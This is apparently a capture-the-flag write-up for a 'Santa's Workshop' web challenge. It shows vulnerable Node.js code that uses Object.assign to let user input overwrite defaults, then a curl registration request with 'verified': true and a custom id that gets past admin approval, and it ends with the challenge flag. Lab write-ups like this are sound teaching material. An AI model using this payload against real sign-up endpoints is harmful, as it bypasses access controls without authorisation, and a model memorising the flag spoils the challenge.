# Santa's Workshop

We've started working on a new website for Santa's Workshop. For the sake of security, only elves verified by Santa can access the website. We need you to perform a pentest for us, we can't afford any breaches before Christmas!

[⬇️ santas_workshop.zip](./santas_workshop.zip)

# Writeup

Started with a login screen, looked at the login code and see that it seems tight enough. Then saw the register API endpoint and `register.html`

![register screen](./assets/register.png)

Registered myself and got a new error `Account not verified. Please wait for admin approval.`, my guess is that Santa is sleeping.. I'll try to verify myself.

After a quick look at the code I see that the post request is sent into the function called `createElf` on register. And we see default values are overwritten by the provided elfData. So if we provide a verified value of true we can create a verified elf and with a custom id.

```js
async function createElf(elfData) {
    const defaults = {
        id: generateElfId(),
        verified: false
    };

    const elf = Object.assign(defaults, elfData); // Flaw: Overwrite defaults with elfData
    elf.password = await bcrypt.hash(elf.password, 12);

    const stmt = db.prepare("INSERT INTO elf (id, username, password, verified) VALUES (?, ?, ?, ?)");
    stmt.run(elf.id, elf.username, elf.password, elf.verified ? 1 : 0);

    return elf.id;
}
```

So I made the following request:

```bash
$ curl -X POST "https://16fb41d891f9513e.julec.tf/api/workshop/register" \
  -H "Host: 16fb41d891f9513e.julec.tf" \
  -H "Content-Type: application/json" \
  --data-raw '{"id": "1337", "username": "t", "password": "123456", "verified": true }'

{"success":true,"message":"Elf registered successfully. Please wait for admin verification."}
````

Now I can login with my new elf and see my flag

![flag](./assets/flag.png)

# Flag

```
JUL{th4nk_y0u_f0r_th3_p3nt3st1ng}
```